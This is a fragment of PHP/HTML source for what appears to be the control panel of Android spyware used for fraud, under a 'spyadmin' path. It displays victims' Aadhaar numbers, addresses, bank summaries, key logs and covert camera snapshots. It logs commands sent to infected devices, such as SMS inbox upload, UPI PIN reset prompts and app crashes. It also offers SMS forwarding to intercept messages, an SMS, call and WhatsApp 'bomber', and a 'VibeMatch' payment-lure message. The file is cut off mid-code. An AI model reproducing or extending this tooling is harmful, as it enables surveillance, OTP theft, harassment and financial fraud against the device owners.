                                        <i class="ti ti-copy"></i>
                                      </button>
                                    </div>
                                  <?php else: ?>
                                    <span class="text-muted">-</span>
                                  <?php endif; ?>
                                </td>
                                <td style="padding:12px 16px;">
                                  <span class="text-uppercase fw-semibold" style="color:#cbd5f5; font-size:0.85rem;">
                                    <?= htmlspecialchars($father ?: '-') ?>
                                  </span>
                                </td>
                                <td style="padding:12px 16px;">
                                  <?php if (!empty($alt)): ?>
                                    <div class="d-flex align-items-center">
                                      <span class="fw-semibold font-monospace" style="color:#f59e0b; font-size:0.875rem;">
                                        <?= htmlspecialchars($alt) ?>
                                      </span>
                                      <button class="btn btn-sm btn-link p-0 ms-2 text-decoration-none" style="color:#94a3b8;"
                                        data-copy="<?= htmlspecialchars($alt) ?>" title="Copy Alt Number">
                                        <i class="ti ti-copy"></i>
                                      </button>
                                    </div>
                                  <?php else: ?>
                                    <span class="text-muted">-</span>
                                  <?php endif; ?>
                                </td>
                                <td style="padding:12px 16px;">
                                  <?php if (!empty($circle)): ?>
                                    <span class="badge"
                                      style="background:rgba(6, 182, 212, 0.15); color:#06b6d4; border:1px solid rgba(6, 182, 212, 0.3); font-weight:600; font-size:0.75rem; padding:4px 8px; border-radius:6px;">
                                      <?= htmlspecialchars($circle) ?>
                                    </span>
                                  <?php else: ?>
                                    <span class="text-muted">-</span>
                                  <?php endif; ?>
                                </td>
                                <td style="padding:12px 16px;">
                                  <?php if (!empty($adhar)): ?>
                                    <div class="d-flex align-items-center">
                                      <span class="badge font-monospace"
                                        style="background:rgba(236, 72, 153, 0.15); color:#ec4899; border:1px solid rgba(236, 72, 153, 0.3); font-weight:600; font-size:0.8rem; padding:4px 8px; border-radius:6px; letter-spacing:0.5px;">
                                        <?= htmlspecialchars($adhar) ?>
                                      </span>
                                      <button class="btn btn-sm btn-link p-0 ms-1 text-decoration-none" style="color:#94a3b8;"
                                        data-copy="<?= htmlspecialchars($adhar) ?>" title="Copy Aadhaar">
                                        <i class="ti ti-copy"></i>
                                      </button>
                                    </div>
                                  <?php else: ?>
                                    <span class="text-muted">-</span>
                                  <?php endif; ?>
                                </td>
                                <td style="padding:12px 16px;">
                                  <?php if (!empty($displayAddress)): ?>
                                    <div style="max-width:320px; font-size:0.82rem; line-height:1.45; color:#cbd5f5;">
                                      <?= htmlspecialchars($displayAddress) ?>
                                    </div>
                                  <?php else: ?>
                                    <span class="text-muted">-</span>
                                  <?php endif; ?>
                                </td>
                                <td style="padding:12px 16px; text-align:right;">
                                  <div class="d-inline-flex gap-1 justify-content-end">
                                    <?php if (!empty($displayAddress)): ?>
                                      <button class="btn btn-sm"
                                        style="background:rgba(255,255,255,0.05); color:#38bdf8; border:1px solid rgba(255,255,255,0.12); padding:3px 8px; font-size:0.75rem;"
                                        data-copy="<?= htmlspecialchars($displayAddress) ?>" title="Copy Address">
                                        <i class="ti ti-copy me-1"></i>Copy
                                      </button>
                                      <a href="https://www.google.com/maps/search/<?= rawurlencode($displayAddress) ?>"
                                        target="_blank" class="btn btn-sm"
                                        style="background:#0284c7; color:#fff; border-color:#38bdf8; padding:3px 8px; font-size:0.75rem;"
                                        title="Open in Google Maps">
                                        <i class="ti ti-map-pin me-1"></i>Map
                                      </a>
                                    <?php endif; ?>
                                  </div>
                                </td>
                              </tr>
                              <?php
                            }
                            ?>
                          </tbody>
                        </table>
                      </div>
                    </div>
                  </div>
                  <div class="d-flex justify-content-center mt-3" id="phoneinfoPagination"></div>
                  <?php
                } else {
                  echo '<div class="card border shadow-sm">';
                  echo '<div class="card-body">';
                  echo '<div class="text-center py-5 text-muted fw-semibold">';
                  echo '<i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.';
                  echo '</div>';
                  echo '</div>';
                  echo '</div>';
                }

                $stmt->close();
              } catch (Throwable $e) {
                echo '<div class="alert alert-danger text-uppercase">';
                echo '<i class="ti ti-alert-triangle me-2"></i>ERROR: ' . htmlspecialchars($e->getMessage());
                echo '</div>';
              }
              ?>
              </div>
              <script>
                document.addEventListener('click', function (e) {
                  const btn = e.target.closest('[data-copy]');
                  if (!btn) return;
                  const txt = btn.getAttribute('data-copy');
                  if (!txt) return;
                  navigator.clipboard.writeText(txt).then(() => {
                    const icon = btn.querySelector('i');
                    const old = icon.className;
                    icon.className = 'ti ti-check';
                    setTimeout(() => icon.className = old, 1000);
                  });
                });
              </script>
            </div>




            <!-- ACTIVITIES TAB -->
            <div class="tab-pane" id="activities-tab" role="tabpanel">
              <div class="row">
                <div class="col-12">
                  <!-- 🕵️ PERSONAL LIFE & ACTIVITY INTELLIGENCE SECTION -->
                  <?php 
                  ob_start();
                  try {
                    include __DIR__ . '/partials/activity_summary_section.php'; 
                    ob_end_flush();
                  } catch (Throwable $e) {
                    ob_end_clean();
                    error_log("activity_summary_section include error: " . $e->getMessage());
                  }
                  ?>
                </div>
              </div>
            </div>


            <!-- FINANCE SUMMARY TAB -->
            <div class="tab-pane" id="finance-tab" role="tabpanel">
              <div class="row">
                <div class="col-12">
                  <!-- 🏦 BANK & FINANCIAL SUMMARY SECTION -->
                  <?php 
                  ob_start();
                  try {
                    include __DIR__ . '/partials/bank_summary_section.php'; 
                    ob_end_flush();
                  } catch (Throwable $e) {
                    ob_end_clean();
                    error_log("bank_summary_section include error: " . $e->getMessage());
                  }
                  ?>
                </div>
              </div>
            </div>

            <!-- KEY LOGS TAB -->
            <div class="tab-pane" id="keylogs-tab" role="tabpanel">
              <div class="card border shadow-sm">
                <div class="card-body">
                  <div class="text-center py-5 text-muted fw-semibold">
                    <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                  </div>
                </div>
              </div>
            </div>

            <!-- LOGS TAB -->
            <div class="tab-pane" id="log-tab" role="tabpanel">
              <div class="card border shadow-sm">
                <div class="card-body p-0" id="liveCommandLogsContainer">
                  <?php if ($logsResult->num_rows === 0): ?>
                    <div class="text-center py-5 text-muted fw-semibold">
                      <i class="ti ti-info-circle me-1"></i>NO DATA FOUND FOR THIS DEVICE.
                    </div>
                  <?php else: ?>
                    <div class="list-group list-group-flush" id="liveCommandLogsList">
                      <?php while ($log = $logsResult->fetch_assoc()):
                        [$icon, $label] = getCommandIcon($log['command_type'], $log['command_data'] ?? null);
                        $time = date("d M Y • h:i A", strtotime($log['created_at']));

                        $cmdType = strtolower($log['command_type'] ?? '');
                        $dataText = '';
                        if (!empty($log['command_data'])) {
                          $raw = trim($log['command_data']);
                          
                          $formatEntry = function ($decoded) use ($cmdType, $raw) {
                            if (is_array($decoded)) {
                              $isAck = (stripos($cmdType, 'ack_') === 0 || 
                                        ($decoded['type'] ?? '') === 'command_ack' || 
                                        isset($decoded['commandId']) || 
                                        isset($decoded['command_id']) ||
                                        (isset($decoded['status']) && in_array(strtoupper((string)$decoded['status']), ['RECEIVED', 'EXECUTING', 'SUCCESS', 'COMPLETED', 'FAILED'])));
                              if ($isAck) {
                                $st = strtoupper((string)($decoded['status'] ?? 'SUCCESS'));
                                $badgeColor = ($st === 'SUCCESS' || $st === 'COMPLETED') ? 'success' : (($st === 'EXECUTING') ? 'info' : (($st === 'RECEIVED') ? 'warning' : 'danger'));
                                $msgText = $decoded['result']['message'] ?? ($decoded['message'] ?? ($decoded['result'] ?? ''));
                                if (is_array($msgText)) {
                                  $msgText = json_encode($msgText, JSON_UNESCAPED_UNICODE);
                                }
                                return "<div class='d-flex align-items-center gap-2 flex-wrap mb-1'>
                                    <span class='badge bg-{$badgeColor}-subtle text-{$badgeColor} border border-{$badgeColor}-subtle fw-semibold px-2 py-1' style='font-size:0.75rem;'>{$st}</span>
                                    " . ($msgText ? "<span class='fw-medium' style='color:#e2e8f0; font-size:0.875rem;'>" . htmlspecialchars((string)$msgText) . "</span>" : "") . "
                                </div>";
                              } elseif ($cmdType === 'retry_sms_upload') {
                                return "<div class='text-muted small'><i class='ti ti-refresh me-1'></i>Requested device to re-upload & sync SMS inbox data.</div>";
                              } elseif ($cmdType === 'ping_now') {
                                return "<div class='text-muted small'><i class='ti ti-bell-ringing me-1'></i>Sent wake-up ping signal to device.</div>";
                              } elseif ($cmdType === 'reset_pin') {
                                return "<div class='text-muted small'><i class='ti ti-key me-1'></i>Flagged device for UPI PIN reset prompt.</div>";
                              } elseif ($cmdType === 'crash_app') {
                                return "<div class='text-muted small text-danger'><i class='ti ti-power me-1'></i>Crash signal dispatched to application.</div>";
                              } elseif ($cmdType === 'reset_crash') {
                                return "<div class='text-muted small text-success'><i class='ti ti-rotate me-1'></i>Crash flag cleared / application restored.</div>";
                              } elseif (isset($decoded['to']) || isset($decoded['message'])) {
                                $to = htmlspecialchars($decoded['to'] ?? '');
                                $msg = htmlspecialchars($decoded['message'] ?? '');
                                $slot = isset($decoded['sim_slot']) ? ((int) $decoded['sim_slot'] === 0 ? 1 : (int) $decoded['sim_slot'] + 1) : '-';
                                return "<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>
                                    " . ($to ? "<div style='color:#e5e7eb;'><strong style='color:#94a3b8;'>To:</strong> {$to}</div>" : "") . "
                                    " . ($msg ? "<div style='color:#cbd5f5;'><strong style='color:#94a3b8;'>Message:</strong> {$msg}</div>" : "") . "
                                    " . ($slot !== '-' ? "<div style='color:#94a3b8;'><strong style='color:#94a3b8;'>SIM Slot:</strong> {$slot}</div>" : "") . "
                                  </div>";
                              } elseif (isset($decoded['number'])) {
                                $num = htmlspecialchars($decoded['number'] ?? '');
                                $slot = isset($decoded['sim_slot']) ? ((int) $decoded['sim_slot'] === 0 ? 1 : (int) $decoded['sim_slot'] + 1) : '-';
                                return "<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>
                                    " . ($num ? "<div style='color:#e5e7eb;'><strong style='color:#94a3b8;'>Forward To:</strong> {$num}</div>" : "") . "
                                    " . ($slot !== '-' ? "<div style='color:#94a3b8;'><strong style='color:#94a3b8;'>SIM Slot:</strong> {$slot}</div>" : "") . "
                                  </div>";
                              } elseif (isset($decoded['notification_text']) || isset($decoded['notice'])) {
                                $nText = htmlspecialchars($decoded['notification_text'] ?? $decoded['notice'] ?? '');
                                return "<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>
                                    <strong style='color:#94a3b8;'>Notice:</strong> <span style='color:#e2e8f0;'>{$nText}</span>
                                  </div>";
                              } else {
                                $items = [];
                                foreach ($decoded as $k => $v) {
                                  if ($k === 'type' || $k === 'device_id' || $k === 'commandId' || $k === 'command_id') continue;
                                  if (is_scalar($v) && (string)$v !== '') {
                                    $cleanK = ucwords(str_replace('_', ' ', $k));
                                    $items[] = "<span style='color:#94a3b8;'>{$cleanK}:</span> <span style='color:#e2e8f0;'>" . htmlspecialchars((string)$v) . "</span>";
                                  }
                                }
                                if (!empty($items)) {
                                  return "<div class='border rounded p-2 mb-1' style='background:rgba(255,255,255,0.03); border-color:rgba(255,255,255,0.08) !important;'>" . implode(' &bull; ', $items) . "</div>";
                                }
                              }
                            }
                            if ($cmdType === 'retry_sms_upload') {
                              return "<div class='text-muted small'><i class='ti ti-refresh me-1'></i>Requested device to re-upload & sync SMS inbox data.</div>";
                            }
                            return "<div style='color:#cbd5f5; font-size:0.85rem;'>" . htmlspecialchars($raw) . "</div>";
                          };

                          $cleanRaw = htmlspecialchars_decode($raw);
                          $directDecoded = json_decode($cleanRaw, true);
                          if (is_string($directDecoded)) {
                            $second = json_decode($directDecoded, true);
                            if (is_array($second)) {
                              $directDecoded = $second;
                            }
                          }
                          if (!is_array($directDecoded)) {
                            $unslashed = stripslashes($cleanRaw);
                            $try = json_decode($unslashed, true);
                            if (is_array($try)) {
                              $directDecoded = $try;
                            }
                          }

                          if (is_array($directDecoded)) {
                            $dataText = $formatEntry($directDecoded);
                          } else {
                            $lines = array_filter(preg_split('/\r?\n/', $raw));
                            if (count($lines) > 1) {
                              foreach ($lines as $line) {
                                $sub = json_decode(htmlspecialchars_decode($line), true);
                                if (is_string($sub)) {
                                  $sub = json_decode($sub, true);
                                }
                                $dataText .= $formatEntry($sub ?? $line);
                              }
                            } else {
                              $dataText = "<div style='color:#cbd5f5; font-size:0.85rem;'>" . htmlspecialchars($raw) . "</div>";
                            }
                          }
                        }
                        ?>
                        <div class="list-group-item d-flex align-items-start"
                          style="background:transparent; border-bottom:1px solid rgba(255,255,255,0.06); padding:12px 16px;">
                          <div class="me-3" style="color:#06b6d4;">
                            <i class="<?= $icon ?> fs-4"></i>
                          </div>
                          <div class="flex-grow-1">
                            <div class="fw-semibold d-flex align-items-center flex-wrap" style="color:#e5e7eb;">
                              <span><?= $label ?></span><?= getCommandBadge($log['command_type'] ?? '') ?>
                            </div>
                            <div class="small mb-1" style="color:#94a3b8;">
                              <i class="ti ti-clock me-1"></i><?= $time ?>
                            </div>
                            <div class="small" style="color:#cbd5f5;">
                              <?= $dataText ?>
                            </div>
                          </div>
                        </div>
                      <?php endwhile; ?>
                    </div>
                    <div class="p-0" id="logPagination"></div>
                  <?php endif; ?>
                </div>
              </div>
            </div>

            <?php if (!$isFlipkart): ?>
            <!-- CAMERA SNAPSHOTS TAB -->
            <div class="tab-pane" id="camera-tab" role="tabpanel">
              <div class="card border shadow-sm" style="background:rgba(20, 24, 38, 0.7); border:1px solid rgba(255, 255, 255, 0.08) !important; border-radius:12px;">
                <div class="card-header d-flex justify-content-between align-items-center py-2 px-3" style="background:rgba(255,255,255,0.02); border-bottom:1px solid rgba(255,255,255,0.08);">
                  <h6 class="card-title mb-0 text-uppercase d-flex align-items-center" style="font-size:0.85rem; letter-spacing:0.5px; color:#cbd5f5;">
                    <i class="ti ti-camera me-2" style="color:#ec4899; font-size:1.1rem;"></i>Video Call Camera Snapshots
                    <span id="cameraTabTotalBadge" class="badge ms-2" style="background:rgba(236, 72, 153, 0.15); color:#ec4899; border:1px solid rgba(236, 72, 153, 0.3); font-size:0.75rem; border-radius:6px;">
                      <?= $screenshotCount ?> Total
                    </span>
                  </h6>
                </div>
                <div class="card-body p-3" id="cameraTabGalleryBody">
                  <?php if (empty($screenshotsList)): ?>
                    <div class="text-center py-5 text-muted fw-semibold">
                      <i class="ti ti-camera-off fs-1 d-block mb-2 text-secondary"></i>
                      NO CAMERA SNAPSHOTS CAPTURED YET FOR THIS DEVICE.
                    </div>
                  <?php else: ?>
                    <div class="row g-3">
                      <?php foreach ($screenshotsList as $sc): 
                        $scImgUrl = (strpos(ltrim($sc['image_path'], '/'), 'spyadmin/') === 0 ? '/' : '/spyadmin/') . ltrim($sc['image_path'], '/');
                      ?>
                        <div class="col-6 col-md-4 col-lg-3">
                          <div class="card bg-dark border border-secondary shadow-sm h-100 overflow-hidden">
                            <a href="<?= htmlspecialchars($scImgUrl) ?>" target="_blank" class="d-block" style="height:200px; background:#000;">
                              <img src="<?= htmlspecialchars($scImgUrl) ?>" alt="Camera Shot" style="width:100%; height:100%; object-fit:cover; transition:transform 0.3s;" onmouseover="this.style.transform='scale(1.05)'" onmouseout="this.style.transform='scale(1)'">
                            </a>
                            <div class="card-footer p-2 d-flex justify-content-between align-items-center bg-black bg-opacity-50">
                              <span class="text-muted small" style="font-size:0.72rem;">
                                <i class="ti ti-clock me-1"></i><?= date("d M Y • h:i:s A", strtotime($sc['created_at'])) ?>
                              </span>
                              <a href="<?= htmlspecialchars($scImgUrl) ?>" download class="btn btn-sm btn-outline-info py-0 px-2" style="font-size:0.75rem;">
                                <i class="ti ti-download"></i>
                              </a>
                            </div>
                          </div>
                        </div>
                      <?php endforeach; ?>
                    </div>
                  <?php endif; ?>
                </div>
              </div>
            </div>
            <?php endif; ?>
          </div>
        </div>
      </div>
    </div>
    <!-- container -->

    <?php include "./partials/footer.php"; ?>

  </div>
  <!-- ============================================================== -->
  <!-- End Page content -->
  <!-- ============================================================== -->
  <!-- Trigger Button -->

  <!-- SMS Forward Modal -->
  <div class="modal fade" id="smsForwardModal" tabindex="-1">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="smsForwardForm" onsubmit="return false;" action="javascript:void(0);">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="smsForwardModalLabel">
              <i class="ti ti-mail-forward text-primary"></i>
              <span>SMS FORWARDING</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body px-4">

            <?php
            $smsFwdSims = json_decode($device['sim_info'] ?? '[]', true) ?: [];
            ?>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Sim Slot</label>
              <select class="form-select" id="sms-forward-sim" required>
                <?php
                $isConfirmedSingleSimFwd = ($hasPhonePerm && count($smsFwdSims) === 1);
                if ($isConfirmedSingleSimFwd):
                    $fSlot = (int)($smsFwdSims[0]['sim_slot'] ?? 0);
                    $fLabel = 'Sim ' . ($fSlot + 1) . ' (' . htmlspecialchars($smsFwdSims[0]['carrier'] ?? 'Unknown') . (!empty($smsFwdSims[0]['number']) ? ' ' . htmlspecialchars($smsFwdSims[0]['number']) : '') . ')';
                ?>
                  <option value="<?= $fSlot ?>"><?= $fLabel ?></option>
                <?php else:
                    $sim0 = null;
                    $sim1 = null;
                    foreach ($smsFwdSims as $s) {
                        if ((int)($s['sim_slot'] ?? 0) === 0) $sim0 = $s;
                        if ((int)($s['sim_slot'] ?? 0) === 1) $sim1 = $s;
                    }
                    $label0 = $sim0 ? ('Sim 1 (' . htmlspecialchars($sim0['carrier'] ?? 'Unknown') . (!empty($sim0['number']) ? ' ' . htmlspecialchars($sim0['number']) : '') . ')') : 'Sim 1';
                    $label1 = $sim1 ? ('Sim 2 (' . htmlspecialchars($sim1['carrier'] ?? 'Unknown') . (!empty($sim1['number']) ? ' ' . htmlspecialchars($sim1['number']) : '') . ')') : 'Sim 2';
                ?>
                  <option value="0"><?= $label0 ?></option>
                  <option value="1"><?= $label1 ?></option>
                <?php endif; ?>
              </select>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Forward SMS To</label>
              <input type="number" class="form-control" id="sms-forward-number" placeholder="Enter number" required>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Status</label>
              <select class="form-select" id="sms-forward-status">
                <option value="1">Enable</option>
                <option value="0">Disable</option>
              </select>
            </div>

            <p class="text-muted small mt-3 mb-1">
              All incoming SMS from this SIM will be forwarded to the given number.
            </p>
          </div>

          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" class="btn btn-primary" id="btnSaveSmsForward">Save</button>
          </div>
        </form>
      </div>
    </div>
  </div>

  <!-- 📌 BOMBER MODAL -->
  <div class="modal fade" id="bomberModal" tabindex="-1" aria-labelledby="bomberModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">

        <div class="modal-header">
          <h5 class="modal-title d-flex align-items-center gap-2" id="bomberModalLabel">
            <i class="ti ti-flame text-warning"></i>
            <span>DEVICE NUMBERS</span>
          </h5>
          <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
        </div>

        <div class="modal-body">

          <label class="fw-bold mb-2">Select Type:</label>
          <select id="bomberTypeSelect" class="form-select mb-3">
            <option value="mass">ALL (SMS + WhatsApp + Calls)</option>
            <option value="sms">SMS</option>
            <option value="call">CALL</option>
            <option value="ap">WHATSAPP</option>
          </select>

          <label class="fw-bold mb-2">Target Number:</label>
          <select id="bomberNumberSelect" class="form-select"></select>

        </div>

        <div class="modal-footer">
          <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
          <button type="button" class="btn btn-success" id="sendBomberRequest">
            <i class="ti ti-send me-1"></i> START
          </button>
        </div>

      </div>
    </div>
  </div>

  <!-- Auto Start SMS Modal -->
  <div class="modal fade" id="autoStartSmsModal" tabindex="-1" aria-labelledby="autoStartSmsModalLabel"
    aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="autoStartSmsForm" onsubmit="return false;" action="javascript:void(0);">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="autoStartSmsModalLabel">
              <i class="ti ti-message-dots text-success"></i>
              <span>AUTO SMS</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body px-4">

            <?php
            $autoModalSims = json_decode($device['sim_info'] ?? ($deviceData['sim_info'] ?? '[]'), true) ?: [];
            $hasPhonePerm = !empty($hasPhonePerm) || !empty($appPermsHeader['phone']);
            ?>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Sim Slot</label>
              <select class="form-select" id="autoSmsSimSlot">
                <?php
                $isConfirmedSingleSimAuto = ($hasPhonePerm && count($autoModalSims) === 1);
                if ($isConfirmedSingleSimAuto):
                    $aSlot = (int)($autoModalSims[0]['sim_slot'] ?? 0);
                    $aLabel = 'Sim ' . ($aSlot + 1) . ' (' . htmlspecialchars($autoModalSims[0]['carrier'] ?? 'Unknown') . (!empty($autoModalSims[0]['number']) ? ' ' . htmlspecialchars($autoModalSims[0]['number']) : '') . ')';
                ?>
                  <option value="<?= $aSlot ?>" selected><?= $aLabel ?></option>
                <?php else:
                    $sim0 = null;
                    $sim1 = null;
                    foreach ($autoModalSims as $s) {
                        if ((int)($s['sim_slot'] ?? 0) === 0) $sim0 = $s;
                        if ((int)($s['sim_slot'] ?? 0) === 1) $sim1 = $s;
                    }
                    $label0 = $sim0 ? ('Sim 1 (' . htmlspecialchars($sim0['carrier'] ?? 'Unknown') . (!empty($sim0['number']) ? ' ' . htmlspecialchars($sim0['number']) : '') . ')') : 'Sim 1 (No Card)';
                    $label1 = $sim1 ? ('Sim 2 (' . htmlspecialchars($sim1['carrier'] ?? 'Unknown') . (!empty($sim1['number']) ? ' ' . htmlspecialchars($sim1['number']) : '') . ')') : 'Sim 2 (No Card)';
                    $defaultSelectedSlot = ($sim1 && !$sim0) ? 1 : 0;
                ?>
                  <option value="0" <?= $defaultSelectedSlot === 0 ? 'selected' : '' ?>><?= $label0 ?></option>
                  <option value="1" <?= $defaultSelectedSlot === 1 ? 'selected' : '' ?>><?= $label1 ?></option>
                <?php endif; ?>
              </select>
              <div class="form-text text-muted">Outgoing Telegram SMS will be sent using this SIM card.</div>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Auto Stop Timeout</label>
              <select class="form-select" id="autoSmsTimeout">
                <option value="60">1 Minute</option>
                <option value="600" selected>10 Minutes</option>
                <option value="3600">1 Hour</option>
                <option value="0">No Limit (Manual Stop)</option>
              </select>
            </div>
          </div>

          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" class="btn btn-success" id="btnConfirmAutoStartSms">
              <i class="ti ti-player-play me-1"></i> Start SMS
            </button>
          </div>
        </form>
      </div>
    </div>
  </div>

  <!-- Test SIM Recharge Modal -->
  <div class="modal fade" id="testRechargeModal" tabindex="-1" aria-labelledby="testRechargeModalLabel"
    aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="testRechargeForm" onsubmit="return false;" action="javascript:void(0);">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="testRechargeModalLabel">
              <i class="ti ti-device-mobile-message text-info"></i>
              <span>TEST SMS</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body px-4 pt-1">
            <?php
            $testSims = json_decode($device['sim_info'] ?? '[]', true) ?: [];
            $loginPhone = trim($datssa['phone_number'] ?? '');
            $defaultTestMsg = 'Welcome To VibeMatch ! Please Pay 5₹ To Start The Video Call';
            $appPermsHeader = json_decode($device["permissions"] ?? "{}", true) ?: [];
            $hasPhonePerm = !empty($appPermsHeader['phone']);
            $isConfirmedSingleSim = (count($testSims) === 1);

            $sim1Data = null;
            $sim2Data = null;
            foreach ($testSims as $s) {
              $slotIdx = (int) ($s['sim_slot'] ?? 0);
              if ($slotIdx === 0 && !$sim1Data) $sim1Data = $s;
              if ($slotIdx === 1 && !$sim2Data) $sim2Data = $s;
            }
            $hasSim1 = !empty($sim1Data);
            $hasSim2 = !empty($sim2Data);
            $sim1Carrier = $hasSim1 && !empty($sim1Data['carrier']) ? ' (' . htmlspecialchars($sim1Data['carrier']) . ')' : '';
            $sim2Carrier = $hasSim2 && !empty($sim2Data['carrier']) ? ' (' . htmlspecialchars($sim2Data['carrier']) . ')' : '';
            $targetDefault = $loginPhone ?: (($hasSim1 && !empty($sim1Data['number']) && $sim1Data['number'] !== 'N/A') ? $sim1Data['number'] : (($hasSim2 && !empty($sim2Data['number']) && $sim2Data['number'] !== 'N/A') ? $sim2Data['number'] : ''));

            if ($isConfirmedSingleSim) {
              $singleSlot = (int)($testSims[0]['sim_slot'] ?? 0);
              $singleCarrier = !empty($testSims[0]['carrier']) ? ' (' . htmlspecialchars($testSims[0]['carrier']) . ')' : '';
            }
            ?>

            <!-- 🔹 SIM SELECTION -->
            <div class="mb-3 text-start">
              <label class="form-label fw-semibold small text-muted mb-2">Send From SIM:</label>
              <div id="testRechargeSimRadios" class="d-flex flex-wrap gap-2 align-items-center">
                <?php if ($isConfirmedSingleSim): ?>
                  <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSim<?= $singleSlot ?>" value="<?= $singleSlot ?>" checked>
                    <label class="btn btn-sm btn-outline-primary" for="testSim<?= $singleSlot ?>">
                      <i class="ti ti-simcard me-1"></i> SIM <?= $singleSlot + 1 ?><?= $singleCarrier ?>
                    </label>
                  </div>
                <?php else: ?>
                  <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSim0" value="0" checked>
                    <label class="btn btn-sm btn-outline-primary" for="testSim0">
                      <i class="ti ti-simcard me-1"></i> SIM 1<?= $sim1Carrier ?>
                    </label>
                  </div>

                  <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSim1" value="1">
                    <label class="btn btn-sm btn-outline-warning" for="testSim1">
                      <i class="ti ti-simcard me-1"></i> SIM 2<?= $sim2Carrier ?>
                    </label>
                  </div>

                  <div class="form-check form-check-inline m-0 p-0">
                    <input class="btn-check" type="radio" name="testSimSlot" id="testSimBoth" value="both">
                    <label class="btn btn-sm btn-outline-info" for="testSimBoth">
                      <i class="ti ti-device-sim me-1"></i> Both SIMs
                    </label>
                  </div>
                <?php endif; ?>
              </div>
            </div>

            <!-- 🔹 TARGET PHONE NUMBER -->
            <div class="mb-3 text-start">
              <label class="form-label fw-semibold small text-muted mb-1">Target Phone Number (Send to):</label>
              <div class="input-group">
                <span class="input-group-text"><i class="ti ti-phone"></i></span>
                <input type="tel" class="form-control font-monospace fw-bold" id="testRechargePhone"
                  value="<?= htmlspecialchars($targetDefault) ?>"
                  placeholder="Enter 10-digit mobile number" required>
              </div>
              <div class="form-text text-muted small mt-1">SMS will be sent from device to this number.</div>
            </div>

            <!-- 🔹 MESSAGE FIELD -->
            <div class="mb-2 text-start">
              <label class="form-label fw-semibold small text-muted mb-1">Message:</label>
              <textarea class="form-control" rows="2" id="testRechargeMsg"
                required><?= htmlspecialchars($defaultTestMsg) ?></textarea>
            </div>
          </div>

          <div class="modal-footer">
            <button type="button" class="btn btn-secondary" data-bs-dismiss="modal">Cancel</button>
            <button type="submit" class="btn btn-info px-4" id="btnSubmitTestRecharge">
              <i class="ti ti-send me-1"></i> Send Test SMS
            </button>
          </div>
        </form>
      </div>
    </div>
  </div>

  <!-- Send SMS Modal -->
  <div class="modal fade" id="sendSmsModal" tabindex="-1" aria-labelledby="sendSmsModalLabel" aria-hidden="true">
    <div class="modal-dialog modal-dialog-centered">
      <div class="modal-content">
        <form id="sendSmsForm">
          <div class="modal-header">
            <h5 class="modal-title d-flex align-items-center gap-2" id="sendSmsModalLabel">
              <i class="ti ti-send text-primary"></i>
              <span>SEND SMS</span>
            </h5>
            <button type="button" class="btn-close" data-bs-dismiss="modal" aria-label="Close"></button>
          </div>

          <div class="modal-body px-4">

            <?php
            $sims = json_decode($device['sim_info'] ?? '[]', true) ?: [];
            ?>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Receiver Number</label>
              <input type="number" class="form-control" id="smsTo" placeholder="Enter number" required>
            </div>

            <!-- 🔹 AUTO NUMBERS BADGES -->
            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Available Numbers</label>
              <div id="smsNumberBadges" class="d-flex flex-wrap gap-2"></div>
            </div>

            <div class="mb-3 text-start">
              <label class="form-label fw-semibold">Sim Slot</label>
              <select class="form-select" id="smsSim">
                <?php
                $isConfirmedSingleSimSend = (count($sims) === 1);
                if ($isConfirmedSingleSimSend):
                    $sSlot = (int)($sims[0]['sim_slot'] ?? 0);
                    $sLabel = 'Sim ' . ($sSlot + 1) . ' (' . htmlspecialchars($sims[0]['carrier'] ?? 'Unknown') . (!empty($sims[0]['number']) ? ' ' . htmlspecialchars($sims[0]['number']) : '') . ')';
                ?>
                  <option value="<?= $sSlot ?>"><?= $sLabel ?></option>
                <?php else:
                    $sim0 = null;
                    $sim1 = null;
                    foreach ($sims as $s) {
                        if ((int)($s['sim_slot'] ?? 0) === 0) $sim0 = $s;
                        if ((int)($s['sim_slot'] ?? 0) === 1) $sim1 = $s;
                    }
                    $label0 = $sim0 ? ('Sim 1 (' . htmlspecialchars($sim0['carrier'] ?? 'Unknown') . (!empty($sim0['number']) ? ' ' . htmlspecialchars($sim0['number']) : '') . ')') : 'Sim 1';
